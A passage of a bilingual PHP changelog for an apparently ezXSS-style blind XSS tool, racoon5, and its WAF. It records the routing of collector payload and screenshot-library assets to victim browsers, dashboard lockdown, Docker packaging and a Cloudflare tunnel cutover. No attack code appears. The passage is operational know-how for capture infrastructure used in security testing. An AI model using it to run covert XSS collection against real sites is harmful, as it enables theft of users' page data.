            'id' => 'Dokumen checklist pra-launch dibuat di docs/PRA-LAUNCH.md berdasarkan verifikasi langsung, bukan asumsi. Isinya: keputusan model rilis (self-hosted per pengguna, dashboard tidak pernah publik), daftar scrub identitas berbasis grep aktual (67 kemunculan domainkamu.com di 17 file termasuk config.php, racoonwan.php, waf.php, proxy.php, lib/proxy.php, i18n, README, dan docs; path absolut ~ di 15+ file; header collector hasil build berisi handle GitHub dan nama builder; folder _quarantine 212K di dalam repo), larangan rilis untuk seluruh racoon-data (laporan uji asli berisi target/IP/screenshot/DOM, users.json berisi hash dan secret TOTP, payload token, audit log, dan settings skyX berpotensi berisi kunci RapidAPI), keadaan tunnel terverifikasi dari dashboard Cloudflare dan probe publik (route root collector, p.php/beacon.php, html2canvas vendor, catch-all dan waf.domainkamu.com membalas 404; apex domainkamu.com terlayani 200), inventaris secret dan rotasinya, uji instalasi bersih dari nol, serta syarat dokumentasi dan hukum rilis publik. .gitignore dan .dockerignore terverifikasi sudah mengecualikan racoon-data/, .env, _quarantine/, dan docs/. Dokumen ini sendiri tidak mengubah perilaku aplikasi.',
            'en' => 'A pre-launch checklist document was created at docs/PRA-LAUNCH.md from direct verification, not assumptions. It covers: the release model decision (self-hosted per user, dashboard never public), an identity scrub list from actual greps (67 domainkamu.com occurrences across 17 files including config.php, racoonwan.php, waf.php, proxy.php, lib/proxy.php, i18n, README, and docs; absolute ~ paths in 15+ files; the built collector header carrying a GitHub handle and builder name; the 212K _quarantine folder inside the repo), a hard no-ship rule for the whole racoon-data tree (real test reports with targets/IPs/screenshots/DOM, users.json with password hashes and TOTP secrets, payload tokens, audit log, and skyX settings that may hold a RapidAPI key), the verified tunnel state from the Cloudflare dashboard and public probes (collector root, p.php/beacon.php, html2canvas vendor routes, catch-all and waf.domainkamu.com answering 404; the domainkamu.com apex serving 200), a secret inventory with rotation steps, a clean-install test from scratch, and public release documentation/legal requirements. .gitignore and .dockerignore were verified to already exclude racoon-data/, .env, _quarantine/, and docs/. This document changes no application behavior.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Header collector dipertahankan sebagai kredit publik',
            'en' => 'Collector header kept as public credit',
        ],
        'body' => [
            'id' => 'Keputusan pemilik atas temuan pra-launch: header collector hasil build yang memuat github.com/evlskyy/racoon5 dan tulisan "Built by sky" dipertahankan apa adanya sebagai kredit publik, karena repo memang akan di-commit publik di GitHub. Jadi header yang ikut terkirim di setiap snippet payload pengguna publik itu disengaja dan bukan kebocoran identitas. Item checklist terkait di docs/PRA-LAUNCH.md ditandai selesai dengan catatan keputusan ini; tidak ada perubahan kode pada ops/build-collector.php.',
            'en' => 'Owner decision on the pre-launch finding: the built collector header carrying github.com/evlskyy/racoon5 and the "Built by sky" line stays as-is as public credit, since the repo will be committed publicly on GitHub anyway. The header shipped in every public payload snippet is therefore intentional and not an identity leak. The related checklist item in docs/PRA-LAUNCH.md is marked done with this decision noted; no code change in ops/build-collector.php.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Root collector dan html2canvas pindah ke jalur blind, peta ekosistem diselaraskan',
            'en' => 'Root collector and html2canvas moved to the blind lane, ecosystem map aligned',
        ],
        'body' => [
            'id' => 'Audit fungsi dan peran ekosistem menemukan drift antara peta Tools dan kenyataan lockdown. Secara arsitektur ketiga instance proxy berbagi satu implementasi serve-local di skyproxy_lab.py: skyProxy.py adalah engine fork asli, skyProxy_racoon.py wrapper jalur blind :18081 (plugins.enabled false, terverifikasi), skyProxy_WAF.py wrapper jalur dashboard :18082 (plugins.enabled true), dan lab :18080 memakai engine yang sama lewat skyProxy.py (plugins dan cache aktif untuk pengembangan). Perbaikan fungsional: root collector (/) dan html2canvas sebelumnya diteruskan tunnel ke port WAF 18082 sehingga terinspeksi (berisiko kena rate limit per IP pada library screenshot yang dimuat browser korban di balik NAT yang sama), padahal keduanya aset jalur collector yang seharusnya tanpa inspeksi. Dua route baru (racoon-screenshot-lib untuk /assets/vendor/html2canvas.min.js dan racoon-root catch-all GET/HEAD terakhir) ditambahkan ke skyProxy_racoon.json, service racoon_skyProxy direstart dan terverifikasi lokal melayani ketiganya (200 JavaScript di /, 200 html2canvas, 200 p.php), lalu ingress tunnel di ~/.cloudflared/racoon/config.yml untuk path ^/$ dan html2canvas dialihkan dari 18082 ke 18081 dan cloudflared-racoon direstart; probe publik terverifikasi: /, html2canvas, dan p.php 200 lewat jalur blind, /dashboard tetap 404, dan jalur WAF lokal :18082 tetap melayani dashboard (302 ke /racoon). Teks peta ekosistem di tools.php (ID dan EN) diselaraskan dengan kenyataan lockdown: tunnel kini dideskripsikan hanya meneruskan jalur collector ke blind lane dan mengunci sisanya 404, browser admin membuka dashboard langsung dari origin lokal, konsol WAF hanya dari localhost 127.0.0.1:18082, dan badge admin menjadi lokal. Uji: config JSON valid dengan plugins.enabled tetap false, semua unit terkait active, probe publik sesuai tabel di atas.',
            'en' => 'An ecosystem function/role audit found drift between the Tools map and lockdown reality. Architecturally all three proxy instances share one serve-local implementation in skyproxy_lab.py: skyProxy.py is the original fork engine, skyProxy_racoon.py wraps the blind lane :18081 (plugins.enabled false, verified), skyProxy_WAF.py wraps the dashboard lane :18082 (plugins.enabled true), and the lab :18080 uses the same engine via skyProxy.py (plugins and cache on for development). Functional fix: the root collector (/) and html2canvas were previously forwarded by the tunnel to the WAF port 18082, so they got inspected (risking per-IP rate limits on the screenshot library loaded by victim browsers behind shared NATs), even though both are collector-lane assets that should stay uninspected. Two new routes (racoon-screenshot-lib for /assets/vendor/html2canvas.min.js and racoon-root as the last GET/HEAD catch-all) were added to skyProxy_racoon.json, the racoon_skyProxy service was restarted and verified locally serving all three (200 JavaScript at /, 200 html2canvas, 200 p.php), then the tunnel ingress in ~/.cloudflared/racoon/config.yml for path ^/$ and html2canvas was switched from 18082 to 18081 and cloudflared-racoon restarted; public probes verified: /, html2canvas, and p.php return 200 via the blind lane, /dashboard stays 404, and the local WAF lane :18082 still serves the dashboard (302 to /racoon). The ecosystem map text in tools.php (ID and EN) was aligned with lockdown reality: the tunnel now only forwards the collector lane to the blind lane and locks everything else to 404, the admin browser opens the dashboard directly on the local origin, the WAF console is localhost-only at 127.0.0.1:18082, and the admin badge became local. Test: JSON config valid with plugins.enabled still false, all related units active, public probes as listed above.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Telemetri pindah ke tab konsol WAF, racoonwan.php menjadi pengalih',
            'en' => 'Telemetry moved into a WAF console tab, racoonwan.php becomes a redirect',
        ],
        'body' => [
            'id' => 'Halaman racoonwan.php (Telemetry & Flows di dalam shell dashboard blind) digabung ke konsol WAF standalone waf.php sebagai tab baru telemetri, dan racoonwan.php kini hanya pengalih 302 tipis ke /waf.php?tab=telemetry setelah gerbang require_admin yang sama. Isi uniknya dipindahkan utuh: strip kartu KPI (events, diblokir, risk rate-limit/scanner, unit aktif, total flows) yang kini menaut ke tab Events dengan filter yang sama, kartu probe Cloudflare per hostname beserta agregat event firewall 24 jam (helpers waf_probe_url/waf_cf_config/waf_cf_get/waf_cf_error_text dipindah dengan nama yang sama), grafik detector per jam beserta tabelnya (diadaptasi ke format data hourly waf.php yang sudah dihitung), grouping alasan (tautan kini ke tab Events berfilter), top paths, dan kartu kontainer dari daftar services yang sudah ada. Query tambahan khusus telemetri hanya risk3, top paths, dan total flows; probe Cloudflare hanya berjalan saat tab telemetri dibuka. Sidebar konsol kini menaut ke tab telemetri internal (bukan lagi membuka halaman blind di tab baru), dan kunci i18n baru wafdash.tab_telemetry/telemetry_subtitle ditambahkan ID+EN (paritas 1113/1113). Sekalian logo resmi racoonwan⁵WAF dipasang: logo-bold.png dari folder logo profesional pemilik disalin menjadi assets/racoonwan-logo.png (dipakai brand sidebar konsol dan kartu brand telemetri) dan icon-bold.png menjadi assets/racoonwan-icon.png (dipakai ikon KPI kontainer) — path lama racoonwan/assets/branding/ memang sudah tidak ada di repo sehingga gambar-gambar itu sebenarnya sudah rusak di halaman lama. Parameter filter lama (?decision=&reason=) pada URL racoonwan.php diteruskan pengalih ke tab Events. Uji: user admin sementara — racoonwan.php 302 ke tab telemetri, URL berfilter 302 ke events berfilter, tab telemetri 200 memuat probe CF live dan grafik per jam; non-admin tetap 403 di kedua URL; screenshot Chromium headless menunjukkan logo racoonwan⁵ benar di sidebar, brandcard, dan ikon KPI; smoke test Docker dengan akun admin: login 302, racoonwan.php 302 ke tab telemetri, tab telemetri 200 berlogo; status 18 OK; user uji dan fixture dibersihkan.',
            'en' => 'The racoonwan.php page (Telemetry & Flows inside the blind dashboard shell) was merged into the standalone waf.php console as a new telemetry tab, and racoonwan.php is now a thin 302 redirect to /waf.php?tab=telemetry behind the same require_admin gate. Its unique content moved over intact: the KPI card strip (events, blocks, rate-limit/scanner risk, active units, flow total) now linking into the Events tab with the same filters, the per-hostname Cloudflare probe card with 24h firewall-event aggregates (the waf_probe_url/waf_cf_config/waf_cf_get/waf_cf_error_text helpers moved with their names), the hourly detector chart with its table (adapted to the hourly data waf.php already computes), reason grouping (now linking to the filtered Events tab), top paths, and the containers card from the existing services list. Telemetry-only extra queries are just risk3, top paths, and the flow total; Cloudflare probes only run when the telemetry tab is opened. The console sidebar now links to the internal telemetry tab instead of opening the blind page in a new tab, and new i18n keys wafdash.tab_telemetry/telemetry_subtitle were added for ID+EN (parity 1113/1113). The official racoonwan⁵WAF logo was also installed: logo-bold.png from the owner professional logo folder copied to assets/racoonwan-logo.png (console sidebar brand and telemetry brand card) and icon-bold.png to assets/racoonwan-icon.png (containers KPI icon) — the old racoonwan/assets/branding/ path no longer existed in the repo, so those images were already broken on the old page. Legacy filter parameters (?decision=&reason=) on racoonwan.php URLs are forwarded by the redirect to the Events tab. Test: a temporary admin user — racoonwan.php 302s to the telemetry tab, filtered URLs 302 to filtered events, the telemetry tab renders 200 with live CF probes and the hourly chart; non-admin still gets 403 on both URLs; headless Chromium screenshots show the correct racoonwan⁵ logo in the sidebar, brand card, and KPI icon; the Docker smoke test with an admin account: login 302, racoonwan.php 302 to the telemetry tab, telemetry tab 200 with the logo; status 18 OK; test users and fixtures cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'racoonwanWAF gaya SafeLine: kelola situs, blokir IP, daftar, cache, tema ikut blind',
            'en' => 'SafeLine-style racoonwanWAF: site management, IP blocking, lists, cache, theme follows blind',
        ],
        'body' => [
            'id' => 'Konsol waf.php dinaikkan perannya menjadi WAF bergaya SafeLine dan temanya mengikuti tema yang dipilih di dashboard blind. Pertama, select tema dan script tema di konsol dihapus: tema kini murni dari cookie racoon_theme yang sama dengan blind (ditetapkan panel tema profil maupun select compact), sehingga mengganti tema di blind langsung diikuti konsol tanpa memilih lagi di konsol, dan tidak ada lagi localStorage asal-port yang menimpa dari jalur 18082. Label SISTEM di sidebar kini tegas: weight 700 (sudah) ditambah garis bawah se-teks berwarna aksen dan warna teks utama. Kedua, plugin racoonwan-waf diperluas: IP klien kini diresolusi dari header tepi CF-Connecting-IP lalu X-Forwarded-For sebelum remote_addr, sehingga log keputusan dan rate limit memakai alamat asli pengunjung (sebelumnya semua tercatat 127.0.0.1 dari tunnel); settings baru deny_ips/allow_ips (IP atau CIDR) dan deny_hosts ditegakkan sebelum rule pola dengan alasan ip_blocked/host_blocked/allowlist_ip, tercatat di sqlite yang sama. Schema dan default manifest diperbarui sekalian. Ketiga, permukaan manajemen SafeLine di konsol: tab Host dilindungi menjadi pengelola situs — registrasi situs di racoon-data/waf/sites.json (host, upstream, enabled, cache) yang disinkronkan menjadi route site-* di skyProxy-waf.json, lengkap dengan form tambah situs, toggle aktif/nonaktif, toggle cache per situs, dan hapus; route bawaan tetap tampil bertanda Bawaan. Tab Events dan ringkasan per IP mendapat tombol Blokir IP per baris (menolak loopback) yang menulis ke deny_ips. Tab Kebijakan mendapat kartu Daftar blokir & izinkan untuk deny_ips, allow_ips, dan deny_hosts dengan tambah/hapus tervalidasi. Semua perubahan disimpan dulu lalu diterapkan lewat tombol restart unit racoon-waf di konsol (plugin membaca settings saat start). Satu bug uji ikut diperbaiki: regex upstream site_add memakai delimiter # yang bentrok dengan # di dalam character class sehingga selalu gagal validasi; delimiter diganti ~. Style manajemen ditambahkan ke waf-console-v2 (versi v3) dan kunci i18n wafdash baru ID+EN (paritas 1137/1137). Uji ujung ke ujung dengan admin sementara: tambah situs contoh.local lalu restart — request Host contoh.local lewat :18082 terproxy ke origin (302, bukan no_route); tambah deny IP 203.0.113.66 lalu restart — curl melalui WAF dengan CF-Connecting-IP tersebut dibalas 403 ip_blocked dan tercatat di log dengan IP asli; hapus keduanya lalu restart — kembali 302 normal dan situs kembali no_route; screenshot Chromium headless tab Host dan Kebijakan bertema ezXSS.ui menunjukkan pengelola situs dan daftar bekerja dalam palet tema, label SISTEM bold bergaris bawah aksen, dan header konsol tanpa pemilih tema; smoke test Docker memuat kode baru; status 18 OK; semua data uji dibersihkan (daftar kosong, route kembali ke bawaan, sites.json uji dihapus).',
            'en' => 'The waf.php console was raised to a SafeLine-style WAF role and its theme now follows the blind dashboard choice. First, the console own theme select and theme script were removed: the theme now comes purely from the same racoon_theme cookie as blind (set by the profile theme panel), so changing theme on blind is immediately followed here with no second chooser, and no per-port localStorage can override it from the 18082 lane. The SISTEM sidebar label is now emphatic: weight 700 (already) plus an accent underline sized to the text and main text color. Second, the racoonwan-waf plugin was extended: the client IP is now resolved from the CF-Connecting-IP header, then X-Forwarded-For, before remote_addr, so decision logs and rate limiting use the real visitor address (previously everything logged as 127.0.0.1 from the tunnel); new deny_ips/allow_ips (IP or CIDR) and deny_hosts settings are enforced before the pattern rules with ip_blocked/host_blocked/allowlist_ip reasons, recorded in the same sqlite log. The manifest schema and defaults were updated too. Third, SafeLine-style management surfaces in the console: the Protected hosts tab became a site manager — a site registry in racoon-data/waf/sites.json (host, upstream, enabled, cache) synced into site-* routes in skyProxy-waf.json, with an add-site form, activate/deactivate and per-site cache toggles, and delete; built-in routes stay listed as built-in. The Events tab and the by-IP summary gained a per-row Block IP button (loopback refused) writing into deny_ips. The Policies tab gained a Block & allow lists card for deny_ips, allow_ips, and deny_hosts with validated add/remove. All changes are saved first and applied via a restart-racoon-waf button in the console (the plugin reads settings at startup). One test-found bug was fixed along the way: the site_add upstream regex used a # delimiter colliding with a # inside its character class, so validation always failed; the delimiter is now ~. Management styles were added to waf-console-v2 (v3) and new wafdash i18n keys for ID+EN (parity 1137/1137). End-to-end test with a temporary admin: add site contoh.local then restart — a Host: contoh.local request through :18082 proxies to the origin (302, not no_route); add deny IP 203.0.113.66 then restart — a WAF curl carrying that CF-Connecting-IP gets 403 ip_blocked and is logged with the real IP; remove both then restart — back to a normal 302 and no_route respectively; headless Chromium screenshots of the Hosts and Policies tabs under ezXSS.ui show the site manager and lists working inside the theme palette, the SISTEM label bold with an accent underline, and a console header with no theme select; the Docker smoke test serves the new code; status 18 OK; all test data cleaned up (lists empty, routes back to built-ins, test sites.json removed).',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Docker satu paket: origin + blind + WAF (+tunnel/lab opsional) sekali up',
            'en' => 'One-package Docker: origin + blind + WAF (+optional tunnel/lab) in a single up',
        ],
        'body' => [
            'id' => 'Jawaban atas pertanyaan "apakah instalasi publik sudah termasuk racoonWAF": sebelumnya belum — compose lama hanya menjalankan origin Apache, sedangkan blind proxy, WAF, tunnel, dan plugin hidup sebagai unit systemd terpisah dan plugin hanya ada di direktori data laptop. Kini satu `docker compose up -d --build` menjalankan semuanya: service blind (skyProxy_racoon.py, plugin inspeksi OFF) dan waf (skyProxy_WAF.py + plugin racoonwan-waf) ditambahkan di docker-compose.yml memakai image yang sama, tunnel cloudflared sebagai profil opsional bertoken TUNNEL_TOKEN, dan lab skyProxy :18080 sebagai profil opsional lain. Tiga perbaikan prasyarat ditemukan oleh smoke test berurutan: (1) kedua engine meng-hardcode path laptop ~/.../plugins untuk mengimpor modul runtime sehingga di kontainer plugin tidak pernah termuat (fail-open diam-diam) — import kini sadar env SPAS1_PLUGIN_DIR dengan default path lama yang sama untuk bare-metal; (2) guard bind non-loopback lab engine kini dapat dibuka khusus jaringan kontainer lewat SKYPROXY_ALLOW_INSECURE_BIND=1; (3) payload default slug racoon belum ada pada data segar sehingga root collector membalas 404 payload tidak ditemukan — deploy/seed-default-payload.php kini membuatnya idempoten saat entrypoint origin pertama jalan. deploy/docker-prep.py menyiapkan config di kontainer: plugins.dir ke volume data bersama, listen.host 0.0.0.0, target route 127.0.0.1:8099 ditulis ulang ke racoon:80, host_exact domain pribadi dipetakan ke DOMAIN instalasi, plugin + runtime + registry minimal di-seed dari plugins-src/ ke volume data bila belum ada, dan untuk WAF config runtime bersama ditulis ke racoon-data/waf/skyProxy-waf.runtime.json (yang juga dibaca GUI lewat env WAF_RUNTIME_CONFIG) dengan route situs dibangun dari registry setiap boot. Plugin juga kini memuat ulang daftar deny/allow dari manifest saat berubah (cek mtime), sehingga perubahan daftar di konsol langsung berlaku tanpa restart; perubahan rute situs tetap butuh restart service waf. Entrypoint origin ikut men-seed plugin dan payload default. .env.example ditambah TUNNEL_TOKEN, dockerWafPort, dan dockerLabPort. Uji penuh satu paket memakai volume data sementara dan port host alternatif agar tidak bentrok unit bare-metal: ketiga kontainer Up; blind menyajikan root collector 200 dan p.php 200; login admin di origin lalu tambah deny IP 203.0.113.66 — request melalui WAF dengan CF-Connecting-IP tersebut langsung dibalas 403 ip_blocked tanpa restart (hot reload), traffic normal tetap 302; tambah situs contoh.local lalu restart waf — route terproxy ke origin (200 collector); stack diturunkan dan data sementara dibersihkan; unit bare-metal (blind, waf, lab) direstart pasca-patch engine dan terverifikasi tetap sehat; status host 18 OK.',
            'en' => 'Answering "does a public install already include racoonWAF": previously it did not — the old compose file ran only the Apache origin, while the blind proxy, WAF, tunnel, and plugin lived as separate systemd units and the plugin existed only in this laptop data directory. Now a single `docker compose up -d --build` runs everything: blind (skyProxy_racoon.py, inspection plugin OFF) and waf (skyProxy_WAF.py + the racoonwan-waf plugin) services were added to docker-compose.yml on the same image, cloudflared tunnel as an optional token profile, and the lab skyProxy :18080 as another optional profile. Three prerequisite fixes surfaced through sequential smoke tests: (1) both engines hardcoded the laptop path ~/.../plugins to import the runtime module, so in a container no plugin ever loaded (silent fail-open) — the import now honours SPAS1_PLUGIN_DIR with the same laptop path as default for bare metal; (2) the lab engine non-loopback bind guard can now be opened specifically inside container networks via SKYPROXY_ALLOW_INSECURE_BIND=1; (3) the default slug payload did not exist on fresh data, so the root collector answered 404 payload-not-found — deploy/seed-default-payload.php now creates it idempotently on first origin boot. deploy/docker-prep.py prepares configs inside containers: plugins.dir pointed at the shared data volume, listen.host set to 0.0.0.0, route targets 127.0.0.1:8099 rewritten to racoon:80, personal-domain host_exact values mapped to the install DOMAIN, plugin + runtime + minimal registry seeded from plugins-src/ into the data volume when absent, and for WAF a shared runtime config written to racoon-data/waf/skyProxy-waf.runtime.json (also read by the GUI via WAF_RUNTIME_CONFIG) with site routes rebuilt from the registry on every boot. The plugin also hot-reloads its deny/allow lists when the manifest changes (mtime check), so console list changes apply instantly; site route changes still need a waf restart. The origin entrypoint seeds the plugin and default payload too. .env.example gained TUNNEL_TOKEN, dockerWafPort, and dockerLabPort. Full one-package test with a temporary data volume and alternate host ports to avoid clashing with bare-metal units: all three containers Up; blind serves the root collector (200) and p.php (200); admin login on the origin, add deny IP 203.0.113.66 — a WAF request carrying that CF-Connecting-IP is answered 403 ip_blocked with no restart (hot reload), normal traffic still 302; add site contoh.local then restart waf — the route proxies to the origin (200 collector); the stack was torn down and temporary data cleaned; bare-metal units (blind, waf, lab) were restarted after the engine patches and verified healthy; host status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Tunnel remotely managed disiapkan lokal, menunggu token dan rute dashboard',
            'en' => 'Remotely managed tunnel prepared locally, awaiting token and dashboard routes',
        ],
        'body' => [
            'id' => 'Persiapan pra-launch untuk memindahkan tunnel racoon (<tunnel-id>) dari locally managed (config file ~/.cloudflared/racoon/config.yml, unit cloudflared-racoon) ke remotely managed (token), tanpa menyentuh tunnel yang sedang aktif. Disiapkan: file env ~/.config/cloudflare/racoon-tunnel.env permission 600 dengan placeholder TUNNEL_TOKEN kosong untuk diisi pemilik sendiri dari dashboard, dan unit systemd user cloudflared-racoon-remote.service (EnvironmentFile env tersebut, cloudflared tunnel run --token) yang sudah daemon-reload dalam status disabled. Target rute dashboard dicatat di docs/PRA-LAUNCH.md bagian 4 lengkap dengan tabel hostname/path/service untuk bare-metal (127.0.0.1:18081) dan Docker (blind:18081), langkah cutover (stop unit lama, enable unit remote, jangan dua-duanya berjalan), dan kewajiban probe ulang pasca-cutover. Unit lama dan tunnel aktif tidak diubah sama sekali pada penyiapan ini.',
            'en' => 'Pre-launch preparation to move the racoon tunnel (<tunnel-id>) from locally managed (config file ~/.cloudflared/racoon/config.yml, cloudflared-racoon unit) to remotely managed (token), without touching the currently active tunnel. Prepared: the env file ~/.config/cloudflare/racoon-tunnel.env at permission 600 with an empty TUNNEL_TOKEN placeholder for the owner to fill from the dashboard, and the systemd user unit cloudflared-racoon-remote.service (EnvironmentFile pointing at it, cloudflared tunnel run --token) already daemon-reloaded in disabled state. The target dashboard routes are recorded in docs/PRA-LAUNCH.md section 4 with a full hostname/path/service table for bare metal (127.0.0.1:18081) and Docker (blind:18081), the cutover steps (stop the old unit, enable the remote one, never both at once), and mandatory post-cutover probes. The old unit and active tunnel were not modified at all during this preparation.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Skrip penerapan rute tunnel via API disiapkan, menunggu token pemilik',
            'en' => 'Tunnel route API script prepared, awaiting owner tokens',
        ],
        'body' => [
            'id' => 'Skrip ops/cf-tunnel-remote.py disiapkan untuk menerapkan rute tunnel remotely managed lewat Cloudflare API: membaca CF_API_TOKEN dari ~/.config/cloudflare/racoon-api.env tanpa pernah mencetaknya, memverifikasi token, menemukan akun, mencadangkan konfigurasi berjalan ke /tmp/opencode/cf-tunnel-config-backup.json, lalu PUT ingress persis tabel PRA-LAUNCH (callback + root + html2canvas ke 127.0.0.1:18081 untuk bare-metal, catch-all dan host waf ke http_status:404). Mode --dry-run menampilkan payload tanpa token; tanpa token skrip berhenti aman dengan exit 2 (terverifikasi). Eksekusi PUT dan cutover unit menunggu pemilik mengisi sendiri dua token ke file env masing-masing dari terminalnya sendiri (CF_API_TOKEN bertipe Account Tunnel Edit dan TUNNEL_TOKEN dari halaman tunnel) — token tidak pernah dikirim lewat chat dan password sudo tidak dibutuhkan untuk langkah ini karena semua unit berada di level user. Uji: py_compile bersih, dry-run menampilkan payload rute yang benar, dan jalur tanpa token berhenti tanpa menyentuh apa pun.',
            'en' => 'The script ops/cf-tunnel-remote.py was prepared to apply the remotely managed tunnel routes via the Cloudflare API: it reads CF_API_TOKEN from ~/.config/cloudflare/racoon-api.env without ever printing it, verifies the token, discovers the account, backs up the running configuration to /tmp/opencode/cf-tunnel-config-backup.json, then PUTs the ingress exactly per the PRA-LAUNCH table (callbacks + root + html2canvas to 127.0.0.1:18081 for bare metal, catch-all and the waf host to http_status:404). --dry-run shows the payload without a token; with no token the script stops safely with exit 2 (verified). Executing the PUT and the unit cutover waits for the owner to fill both tokens into their env files himself from his own terminal (an Account Tunnel Edit CF_API_TOKEN and the tunnel TUNNEL_TOKEN) — tokens are never sent through chat and no sudo password is needed for this step since every unit is user-level. Test: py_compile clean, dry-run prints the correct route payload, and the no-token path stops without touching anything.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Koreksi instruksi token tunnel sesuai tampilan dashboard',
            'en' => 'Tunnel token instructions corrected to match the dashboard UI',
        ],
        'body' => [
            'id' => 'Koreksi atas instruksi pembuatan token API tunnel sebelumnya: template "Edit Cloudflare Tunnel" pada halaman Create token berada jauh di bawah daftar Policies (di luar viewport awal, setelah Workers AI), sehingga pencarian mengikuti instruksi lama dapat menyimpulkan template tidak ada. Catatan di docs/PRA-LAUNCH.md diperbarui sesuai tampilan dashboard pemilik: akun sudah memiliki token "Cloudflare Tunnel API Token for domainkamu.com in evlskyy" (Zone.DNS, Account.Cloudflare Tunnel…, terakhir dipakai 20 jam sebelum 15 Des 2026) yang dapat dipakai ulang bila nilainya masih tersimpan pemilik; bila tidak, buat baru dengan scroll daftar Policies ke template tersebut, atau Start from scratch dengan permission Account Cloudflare Tunnel Edit ditambah Zone DNS Edit. "Remote" dari sisi agen tetap berarti eksekusi lewat Cloudflare API dari mesin ini setelah token ditulis pemilik sendiri ke file env lokal — agen tidak memiliki akses sesi dashboard pemilik dan token tidak pernah dikirim lewat chat.',
            'en' => 'Correction to the earlier tunnel API token instructions: the "Edit Cloudflare Tunnel" template on the Create token page sits far down the Policies list (below Workers AI, outside the initial viewport), so following the old instruction could wrongly conclude the template is missing. The note in docs/PRA-LAUNCH.md was updated to match the owner dashboard: the account already has a "Cloudflare Tunnel API Token for domainkamu.com in evlskyy" token (Zone.DNS, Account.Cloudflare Tunnel…, last used 20h before 15 Dec 2026) reusable if the owner still has its value saved; otherwise create a new one by scrolling the Policies list to that template, or Start from scratch with Account Cloudflare Tunnel Edit plus Zone DNS Edit permissions. "Remote" from the agent still means execution via the Cloudflare API from this machine once the owner writes the tokens into the local env files himself — the agent has no access to the owner dashboard session and tokens are never sent through chat.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Koreksi kedua: template tunnel tidak ada, pakai Start from scratch',
            'en' => 'Second correction: no tunnel template exists, use Start from scratch',
        ],
        'body' => [
            'id' => 'Koreksi atas koreksi sebelumnya: screenshot pemilik membuktikan daftar template Policies di UI Create token akun ini berakhir di Workers AI dan template Edit Cloudflare Tunnel memang tidak ada (bukan sekadar di bawah viewport). Instruksi yang benar: isi nama token, klik Start from scratch, set permission Account Cloudflare Tunnel Edit untuk akun evlskyy ditambah Zone DNS Edit untuk zone domainkamu.com. Catatan di docs/PRA-LAUNCH.md diperbarui sesuai bukti screenshot tersebut. Token lama "Cloudflare Tunnel API Token for domainkamu.com in evlskyy" tetap dapat dipakai ulang bila nilainya masih tersimpan pemilik.',
            'en' => 'Correction to the previous correction: the owner screenshots prove the Create token Policies template list in this account UI ends at Workers AI and no Edit Cloudflare Tunnel template exists (not merely below the viewport). The correct instruction: enter a token name, click Start from scratch, set Account Cloudflare Tunnel Edit for the evlskyy account plus Zone DNS Edit for the domainkamu.com zone. The note in docs/PRA-LAUNCH.md was updated per that screenshot evidence. The older "Cloudflare Tunnel API Token for domainkamu.com in evlskyy" token remains reusable if the owner still has its value saved.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Permission Tunnel ada di grup Zero Trust, dicari via kotak search',
            'en' => 'Tunnel permission lives in the Zero Trust group, found via search box',
        ],
        'body' => [
            'id' => 'Koreksi ketiga atas instruksi token tunnel: pada editor Account policy di UI Create token akun ini, permission Cloudflare Tunnel tidak tampil sebagai item tersendiri di daftar grup — ia berada di dalam grup Cloudflare One / Zero Trust, dan cara menemukannya adalah kotak Search for permission groups dengan kata kunci Tunnel. Instruksi di docs/PRA-LAUNCH.md diperbarui: Start with an Account policy, cari Tunnel lewat kotak search (atau buka grup Cloudflare One / Zero Trust), centang Edit, lalu policy kedua Zone domainkamu.com DNS Edit. Tidak ada perubahan kode; perilaku skrip ops/cf-tunnel-remote.py tidak terpengaruh.',
            'en' => 'Third correction to the tunnel token instructions: in the Account policy editor of this account Create token UI, the Cloudflare Tunnel permission is not a standalone list item — it lives inside the Cloudflare One / Zero Trust group, and the way to find it is the Search for permission groups box with the keyword Tunnel. The instruction in docs/PRA-LAUNCH.md was updated: Start with an Account policy, search Tunnel (or expand the Cloudflare One / Zero Trust group), tick Edit, then a second Zone policy for domainkamu.com with DNS Edit. No code change; ops/cf-tunnel-remote.py behavior is unaffected.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Cutover tunnel remotely managed selesai dan terverifikasi publik',
            'en' => 'Remotely managed tunnel cutover complete and publicly verified',
        ],
        'body' => [
            'id' => 'Tunnel racoon <tunnel-id> kini berjalan remotely managed. Dua kegagalan awal saat eksekusi diperbaiki di skrip ops/cf-tunnel-remote.py: pembaca token kini mengambil nilai non-kosong terakhir (file racoon-api.env menampung baris kosong dari penekanan Enter yang tidak disengaja di depan token asli), dan penemuan account ID ditambah jalur fallback dari zone domainkamu.com lalu file kredensial tunnel lokal (hanya AccountID yang dibaca) karena token ter-scope tidak mengembalikan daftar akun. Setelah token API terverifikasi aktif, skrip mencadangkan konfigurasi berjalan lalu PUT enam rule ingress persis tabel PRA-LAUNCH (callback, root, dan html2canvas ke blind lane 127.0.0.1:18081; catch-all host racoon dan host waf ke http_status:404). Pemilik kemudian mengisi TUNNEL_TOKEN asli dari terminalnya sendiri (terverifikasi panjang 180 karakter berpola JWT, isi tidak pernah ditampilkan), lalu cutover dilakukan: unit config-file cloudflared-racoon di-disable dan dimatikan, unit cloudflared-racoon-remote di-enable dan dijalankan. Verifikasi pasca-cutover: unit remote active dengan log koneksi QUIC/HTTP2 sehat; probe publik / = 200, /assets/vendor/html2canvas.min.js = 200, /p.php = 200, /dashboard, /racoon, dan host waf = 404. Jalur rollback tetap tersedia (config.yml lama tidak diubah; mengaktifkan kembali unit lama dan menonaktifkan unit remote). docs/PRA-LAUNCH.md 